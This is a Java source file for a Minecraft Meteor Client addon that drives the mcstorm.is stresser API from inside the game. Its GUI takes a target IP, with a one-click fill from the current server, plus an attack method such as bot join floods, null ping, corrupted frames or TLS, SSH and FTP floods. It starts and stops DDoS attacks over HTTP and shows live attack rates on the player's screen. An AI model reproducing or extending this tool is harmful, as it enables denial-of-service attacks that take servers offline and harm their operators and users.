package org.darkreaper.darkhack.systems;

import com.google.gson.Gson;
import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import io.socket.client.IO;
import io.socket.client.Socket;
import meteordevelopment.meteorclient.MeteorClient;
import meteordevelopment.meteorclient.events.packets.PacketEvent;
import meteordevelopment.meteorclient.gui.GuiTheme;
import meteordevelopment.meteorclient.gui.renderer.GuiRenderer;
import meteordevelopment.meteorclient.gui.widgets.WLabel;
import meteordevelopment.meteorclient.gui.widgets.WWidget;
import meteordevelopment.meteorclient.gui.widgets.containers.WTable;
import meteordevelopment.meteorclient.gui.widgets.input.WDropdown;
import meteordevelopment.meteorclient.gui.widgets.input.WIntEdit;
import meteordevelopment.meteorclient.gui.widgets.input.WTextBox;
import meteordevelopment.meteorclient.gui.widgets.pressable.WButton;
import meteordevelopment.meteorclient.settings.*;
import meteordevelopment.meteorclient.systems.System;
import meteordevelopment.meteorclient.systems.Systems;
import meteordevelopment.meteorclient.utils.player.ChatUtils;
import meteordevelopment.orbit.EventHandler;
import meteordevelopment.orbit.EventPriority;
import net.minecraft.client.network.ServerInfo;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.network.packet.s2c.play.OverlayMessageS2CPacket;
import net.minecraft.text.MutableText;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.DecimalFormat;
import java.util.Timer;
import java.util.TimerTask;

import static meteordevelopment.meteorclient.MeteorClient.mc;

public class McStorm extends System<McStorm> {

    public static final Settings settings = new Settings();
    private static final SettingGroup sgApi = settings.createGroup("Api");
    private static final SettingGroup sgSettings = settings.createGroup("Settings");

    // API

    private static final Setting<String> apiKey = sgApi.add(new StringSetting.Builder()
        .name("api-key")
        .defaultValue("")
        .visible(() -> false)
        .build()
    );

    private static final Setting<String> userId = sgApi.add(new StringSetting.Builder()
        .name("user-id")
        .defaultValue("")
        .visible(() -> false)
        .build()
    );

    // Settings

    private static final Setting<Method> methodSetting = sgSettings.add(new EnumSetting.Builder<Method>()
        .name("method")
        .defaultValue(Method.FREE_Join)
        .visible(() -> false)
        .build()
    );

    private static final Setting<Network> networkSetting = sgSettings.add(new EnumSetting.Builder<Network>()
        .name("network")
        .defaultValue(Network.DELTA)
        .visible(() -> false)
        .build()
    );

    private static final Setting<Integer> timeSetting = sgSettings.add(new IntSetting.Builder()
        .name("time")
        .defaultValue(30)
        .min(30)
        .max(3600)
        .visible(() -> false)
        .build()
    );

    private static final Setting<Integer> protocolSetting = sgSettings.add(new IntSetting.Builder()
        .name("protocol")
        .defaultValue(762)
        .min(4)
        .max(762)
        .visible(() -> false)
        .build()
    );

    private static final Setting<Integer> concurrentSetting = sgSettings.add(new IntSetting.Builder()
        .name("concurrent")
        .defaultValue(1)
        .min(1)
        .max(2)
        .visible(() -> false)
        .build()
    );

    private static final Setting<String> addressSetting = sgSettings.add(new StringSetting.Builder()
        .name("address")
        .defaultValue("")
        .visible(() -> false)
        .build()
    );

    public McStorm() {
        super("mcstorm");
    }

    public static McStorm get() {
        return Systems.get(McStorm.class);
    }

    // Widgets Function

    public static WWidget getWidget(GuiTheme theme) {
        WTable table = theme.table();

        table.add(theme.label("Lets you use MCSTORM within Minecraft.")).padRight(-999).expandCellX().widget();

        table.row();

        table.add(theme.horizontalSeparator("Info")).expandX().minWidth(100).widget();

        table.row();

        cpsLabel = table.add(theme.label("CPS: NaN")).padRight(-999).expandCellX().widget();
        table.row();
        responsesLabel = table.add(theme.label("Responses: NaN")).padRight(-999).expandCellX().widget();
        table.row();
        WLabel errors = table.add(theme.label("Error: NaN")).padRight(-999).expandCellX().widget();

        table.row();

        table.add(theme.horizontalSeparator("Settings")).expandX().minWidth(100).widget();

        table.row();

        table.add(theme.label("Method")).expandX().widget();
        WDropdown<Method> method = table.add(theme.dropdown(method().get())).expandX().minWidth(100).widget();
        method.tooltip = "Choose the method to use.";
        method.action = () -> method().set(method.get());

        WButton resetMethod = table.add(theme.button(GuiRenderer.RESET)).widget();
        resetMethod.action = () -> {
            method().reset();
            method.set(method().get());
        };

        table.row();

        table.add(theme.label("Network")).expandX().widget();
        WDropdown<Network> network = table.add(theme.dropdown(network().get())).minWidth(120).widget();
        network.tooltip = "Choose the network to use.";
        network.action = () -> network().set(network.get());

        WButton resetNetwork = table.add(theme.button(GuiRenderer.RESET)).widget();
        resetNetwork.action = () -> {
            network().reset();
            network.set(network().get());
        };

        table.row();

        table.add(theme.label("Time")).expandX().widget();
        WIntEdit time = table.add(theme.intEdit(time().get(), 30, 3600, 30, 3600, true)).expandX().minWidth(100).widget();
        time.tooltip = "Duration of the attack in seconds.";
        time.action = () -> time().set(time.get());

        WButton resetTime = table.add(theme.button(GuiRenderer.RESET)).widget();
        resetTime.action = () -> {
            time().reset();
            time.set(time().get());
        };

        table.row();

        table.add(theme.label("Protocol")).expandX().widget();
        WIntEdit protocol = table.add(theme.intEdit(protocol().get(), 4, 762, 4, 762, true)).expandX().minWidth(100).widget();
        protocol.tooltip = "Duration of the attack in seconds.";
        protocol.action = () -> protocol().set(protocol.get());

        WButton resetProtocol = table.add(theme.button(GuiRenderer.RESET)).widget();
        resetProtocol.action = () -> {
            protocol().reset();
            protocol.set(protocol().get());
        };

        table.row();

        table.add(theme.label("Concurrent")).expandX().widget();
        WIntEdit concurrent = table.add(theme.intEdit(concurrent().get(), 1, 2, 1, 2, true)).expandX().minWidth(100).widget();
        concurrent.tooltip = "Number of concurrent attacks.";
        concurrent.action = () -> concurrent().set(concurrent.get());

        WButton resetConcurrent = table.add(theme.button(GuiRenderer.RESET)).widget();
        resetConcurrent.action = () -> {
            concurrent().reset();
            concurrent.set(concurrent().get());
        };

        table.row();

        table.add(theme.label("IP Address")).expandX().widget();
        WTextBox address = table.add(theme.textBox(address().get())).expandX().minWidth(100).widget();
        address.tooltip = "Enter the IP address of the server to attack.";
        address.action = () -> address().set(address.get());

        WButton addressReset = table.add(theme.button(GuiRenderer.RESET)).widget();
        addressReset.action = () -> {
            address().reset();
            address.set(address().get());
        };

        table.row();

        table.add(theme.label("")).expandX().widget();
        WButton setAddress = table.add(theme.button("Fill IP Address")).expandX().minWidth(100).widget();
        setAddress.tooltip = "Fill the IP address with the current server's one.";
        setAddress.action = () -> {
            if (mc.world == null) return;

            ServerInfo server = mc.getCurrentServerEntry();

            if (server == null) return;

            address().set(server.address);
            address.set(address().get());
        };

        WButton spacing = table.add(theme.button(GuiRenderer.CIRCLE)).widget();
        spacing.visible = false;

        table.row();

        table.add(theme.horizontalSeparator("API")).expandX().minWidth(100).widget();

        table.row();

        table.add(theme.label("API Key")).expandX().widget();
        WTextBox api = table.add(theme.textBox(api().get())).expandX().minWidth(100).widget();
        api.tooltip = "Enter your MCSTORM API key.";
        api.action = () -> {
            api().set(api.get());

            getPlan(network, time, concurrent);
        };

        WButton apiReset = table.add(theme.button(GuiRenderer.RESET)).widget();
        apiReset.action = () -> {
            api().reset();
            api.set(api().get());
        };

        table.row();

        table.add(theme.horizontalSeparator("Actions")).expandX().minWidth(100).widget();

        table.row();

        WButton attack = table.add(theme.button("Start Attack")).expandX().minWidth(100).widget();
        attack.tooltip = "Attack the server.";
        attack.action = () -> attack(errors, api().get(), address().get(), time().get(), network().get().networkValue, concurrent().get(), protocol().get(), method().get().methodName);

        table.row();

        WButton stop = table.add(theme.button("Stop Attack")).expandX().minWidth(100).widget();
        stop.tooltip = "Stop running attack.";
        stop.action = () -> stop(errors);

        return table;
    }

    // Attack Function

    public static void attack(WLabel errors, String token, String ip, int time, String network, int concurrent, int protocol, String method) {
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(apiUrl + "/start_attack").openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

            String data = "token=" + token
                + "&ipport=" + ip
                + "&time=" + time
                + "&network=" + network
                + "&concurrent=" + concurrent
                + "&protocol=" + protocol
                + "&method=" + method;

            byte[] out = data.getBytes(StandardCharsets.UTF_8);

            OutputStream stream = conn.getOutputStream();
            stream.write(out);

            int responseCode = conn.getResponseCode();

            if (responseCode != 200) {
                BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getErrorStream()));
                String response = reader.readLine();
                reader.close();
                JsonObject jsonObject = new Gson().fromJson(response, JsonObject.class);

                String error = jsonObject.get("error").getAsString();
                String formattedError = formatErrorMessage(error);

                if (errors != null) errors.set("Error: " + formattedError);
                ChatUtils.error("Failed to start the attack: " + formattedError);
            } else {
                BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                String response = reader.readLine();
                reader.close();
                JsonObject jsonObject = new Gson().fromJson(response, JsonObject.class);

                stormCode = jsonObject.get("storm_code").getAsString();

                if (errors != null) errors.set("Error: NaN");
                ChatUtils.info("Attack successfully started!");

                socketListener(network, method, time);
            }

            conn.disconnect();
        } catch (IOException e) {
            ChatUtils.error("Failed to start the attack, check your logs for more details!");
            errors.set("Error: Connection Failed");
            e.printStackTrace();
        }
    }

    // Stop Function

    public static void stop(WLabel errors) {
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(apiUrl + "/stop_attack").openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

            String data = "storm_code=" + stormCode;

            byte[] out = data.getBytes(StandardCharsets.UTF_8);

            OutputStream stream = conn.getOutputStream();
            stream.write(out);

            int responseCode = conn.getResponseCode();

            if (responseCode != 200) {
                BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getErrorStream()));
                String response = reader.readLine();
                reader.close();
                JsonObject jsonObject = new Gson().fromJson(response, JsonObject.class);

                String error = jsonObject.get("error").getAsString();
                String formattedError = formatErrorMessage(error);

                if (errors != null) errors.set("Error: " + formattedError);
                ChatUtils.error("Failed to stop the attack: " + formattedError);
            } else {
                if (timer != null) timer.cancel();

                if (mc.player != null && mc.inGameHud != null)
                    mc.inGameHud.setOverlayMessage(Text.of(""), true);

                if (cpsLabel != null) cpsLabel.set("CPS: NaN");
                if (responsesLabel != null) responsesLabel.set("Responses: NaN");

                if (errors != null) errors.set("Error: NaN");
                ChatUtils.info("Attack successfully stopped!");
            }

            conn.disconnect();
        } catch (IOException e) {
            ChatUtils.error("Failed to stop the attack, check your logs for more details!");
            errors.set("Error: Connection Failed");
            e.printStackTrace();
        }
    }

    // Error Formatter

    private static String formatErrorMessage(String error) {
        String[] words = error.split("_");
        StringBuilder formattedError = new StringBuilder();
        for (String word : words) {
            String capitalizedWord = word.substring(0, 1).toUpperCase() + word.substring(1);
            formattedError.append(capitalizedWord).append(" ");
        }
        return formattedError.toString().trim();
    }

    // Socket Listener Function

    private static void socketListener(String network, String method, int time) {
        if (network.equals("1") || network.equals("2") || network.equals("4")) {
            switch (network) {
                case "1" -> network = "DELTA";
                case "2" -> network = "GAMMA";
                case "4" -> network = "ALPHA";
            }
        }

        try {
            Socket socket = IO.socket("https://" + domain + ":8443/");

            MeteorClient.EVENT_BUS.subscribe(McStorm.class);

            socket.on(Socket.EVENT_CONNECT, args -> {
                timer = new Timer();

                TimerTask task = new TimerTask() {
                    int count = time;

                    @Override
                    public void run() {
                        if (count <= 0) {
                            cpsLabel.set("CPS: NaN");
                            responsesLabel.set("Responses: NaN");

                            MeteorClient.EVENT_BUS.unsubscribe(McStorm.class);

                            socket.disconnect();
                            timer.cancel();

                            return;
                        }

                        socket.emit("getdata", userId().get());
                        count--;
                    }
                };

                timer.schedule(task, 0, 1000);
            });

            String finalNetwork = network;

            socket.on("data", args -> {
                for (Object arg : args) {
                    JsonArray jsonArray = new Gson().fromJson(arg.toString(), JsonArray.class);
                    int totalCps = 0;
                    int totalResponses = 0;
                    // int averageResponses = 0;
                    // int attemptedCps = 0;
                    int targetCps = 0;

                    for (JsonElement element : jsonArray) {
                        JsonObject jsonObject = element.getAsJsonObject();
                        boolean isYours = jsonObject.get("yours").getAsBoolean();

                        if (isYours) {
                            java.lang.System.out.println(jsonObject);

                            int cps = jsonObject.get("proxy_cps").getAsInt();
                            totalCps += cps;

                            int responses = jsonObject.get("accepted_cps").getAsInt();
                            totalResponses += responses;

                            // int average = jsonObject.get("average_cps").getAsInt();
                            // averageResponses += average;

                            // int attempted = jsonObject.get("server_cps").getAsInt();
                            // attemptedCps += attempted;

                            int target = jsonObject.get("cps").getAsInt();
                            targetCps += target;
                        }
                    }

                    if (cpsLabel != null) cpsLabel.set("CPS: " + totalCps);
                    if (responsesLabel != null) responsesLabel.set("Responses: " + totalResponses);

                    if (mc.player != null && mc.inGameHud != null) {
                        String[] arrows = {"|", "/", "─", "\\"};
                        int arrowIndex = (int) (java.lang.System.currentTimeMillis() / 1000) % arrows.length;
                        String arrow = arrows[arrowIndex];

                        MutableText overlayText = Text.literal("")
                            .append(Text.literal("Running: ").formatted(Formatting.GRAY))
                            .append(Text.literal(arrow).formatted(Formatting.BLUE))
                            .append(Text.literal(" ▪ ").formatted(Formatting.AQUA))
                            .append(Text.literal("Network: ").formatted(Formatting.GRAY))
                            .append(Text.literal(finalNetwork).formatted(Formatting.WHITE))
                            .append(Text.literal(" ▪ ").formatted(Formatting.AQUA))
                            .append(Text.literal("Method: ").formatted(Formatting.GRAY))
                            .append(Text.literal(method).formatted(Formatting.LIGHT_PURPLE))
                            .append(Text.literal(" ▪ ").formatted(Formatting.AQUA))
                            .append(Text.literal("Target CPS: ").formatted(Formatting.GRAY))
                            .append(Text.literal(formatNumber(targetCps)).formatted(Formatting.RED))
                            .append(Text.literal(" ▪ ").formatted(Formatting.AQUA))
                            .append(Text.literal("CPS: ").formatted(Formatting.GRAY))
                            .append(Text.literal(formatNumber(totalCps)).formatted(Formatting.GREEN))
                            .append(Text.literal(" ▪ ").formatted(Formatting.AQUA))
                            .append(Text.literal("Responses: ").formatted(Formatting.GRAY))
                            .append(Text.literal(formatNumber(totalResponses)).formatted(Formatting.GOLD));
                        mc.inGameHud.setOverlayMessage(overlayText, true);
                    }
                }
            });

            socket.connect();
        } catch (Exception e) {
            ChatUtils.error("Failed to retrieve CPS and Responses, check your logs for more details!");
            e.printStackTrace();
        }
    }

    // Number Formatter

    private static String formatNumber(int number) {
        DecimalFormat decimalFormat = new DecimalFormat("#,##0");

        if (number >= 1000000) {
            double formattedNumber = number / 1000000.0;
            decimalFormat.applyPattern("#,##0.000");
            return decimalFormat.format(formattedNumber) + "M";
        } else if (number >= 1000) {
            double formattedNumber = number / 1000.0;
            decimalFormat.applyPattern("#,##0.00");
            return decimalFormat.format(formattedNumber) + "k";
        } else {
            return decimalFormat.format(number);
        }
    }

    // Plan Function

    public static void getPlan(WDropdown<Network> dropdown, WIntEdit time, WIntEdit concurrent) {
        if (api().get().length() == 64 && api().get().matches("^[A-Z0-9]+$")) {
            try {
                HttpURLConnection conn = (HttpURLConnection) new URL(apiUrl + "/planinfo?token=" + api().get()).openConnection();
                conn.setRequestMethod("GET");

                BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                StringBuilder response = new StringBuilder();
                String line;
                while ((line = reader.readLine()) != null) {
                    response.append(line);
                }
                reader.close();

                JsonObject jsonObject = new Gson().fromJson(response.toString(), JsonObject.class);

                if (jsonObject == null) {
                    java.lang.System.out.println("API response is null, maybe incorrect token? (ignore if you typed the token instead of pasting it)");
                    conn.disconnect();
                    return;
                }

                userId().set(jsonObject.get("user_id").getAsString());

                JsonObject networks = jsonObject.getAsJsonObject("plan").getAsJsonObject("networks");
                int highestNetwork = 0;
                int highestConcurrent = 0;
                int highestTime = 0;
                for (String network : networks.keySet()) {
                    int networkValue = Integer.parseInt(network);
                    if (networkValue > highestNetwork) {
                        highestNetwork = networkValue;
                        highestConcurrent = networks.getAsJsonObject(network).get("concurrent").getAsInt();
                        highestTime = networks.getAsJsonObject(network).get("time").getAsInt();
                    }
                }

                switch (highestNetwork) {
                    case 1 -> network().set(Network.DELTA);
                    case 2 -> network().set(Network.GAMMA);
                    default -> network().set(Network.ALPHA);
                }

                if (dropdown != null) dropdown.set(network().get());
                time().set(highestTime);
                if (time != null) time.set(time().get());
                concurrent().set(highestConcurrent);
                if (concurrent != null) concurrent.set(concurrent().get());

                conn.disconnect();
            } catch (IOException e) {
                java.lang.System.out.println("API response is invalid, maybe incorrect token? (ignore if you typed the token instead of pasting it)");
                e.printStackTrace();
                time().set(30);
                if (time != null) time.set(time().get());
            }
        }
    }

    // Receive Packet Event

    @EventHandler(priority = EventPriority.HIGHEST + 1)
    public static void onReceivePacket(PacketEvent.Receive event) {
        if (event.packet instanceof OverlayMessageS2CPacket) {
            event.cancel();
        }
    }

    @Override
    public NbtCompound toTag() {
        NbtCompound tag = new NbtCompound();

        tag.put("settings", settings.toTag());

        return tag;
    }

    @Override
    public McStorm fromTag(NbtCompound tag) {
        settings.fromTag(tag.getCompound("settings"));

        return this;
    }

    // API Key

    public static Setting<String> api() {
        return apiKey;
    }

    // User ID

    private static Setting<String> userId() {
        return userId;
    }

    // Method

    private static Setting<Method> method() {
        return methodSetting;
    }

    // Network

    private static Setting<Network> network() {
        return networkSetting;
    }

    // Time

    private static Setting<Integer> time() {
        return timeSetting;
    }

    // Protocol

    private static Setting<Integer> protocol() {
        return protocolSetting;
    }

    // Concurrent

    private static Setting<Integer> concurrent() {
        return concurrentSetting;
    }

    // Address

    private static Setting<String> address() {
        return addressSetting;
    }

    public enum Method {
        FREE_Join("join"),
        BASIC_LegitNamesJoin("legitnamejoin"),
        BASIC_MOTD("motd"),
        BASIC_MOTDJoin("motdjoin"),
        PREMIUM_LongNames("longnames"),
        PREMIUM_Handshake("handshake"),
        PREMIUM_InvalidGameState("invalidstate"),
        PREMIUM_CorruptedFrame("corruptedframe"),
        PREMIUM_NullPing("nullping"),
        FREE_HTTP("http"),
        BASIC_SSH("ssh"),
        BASIC_FTP("ftp"),
        BASIC_RandomPacket("randompacket"),
        PREMIUM_TLSHandshake("tls");

        public final String methodName;

        Method(String methodName) {
            this.methodName = methodName;
        }
    }

    public enum Network {
        DELTA("1"),
        GAMMA("2"),
        ALPHA("4");

        public final String networkValue;

        Network(String networkValue) {
            this.networkValue = networkValue;
        }
    }

    private static WLabel cpsLabel;

    private static WLabel responsesLabel;

    private static String stormCode;

    private static final String domain = "mcstorm.is";

    private static final String apiUrl = "https://api." + domain;

    private static Timer timer;
}
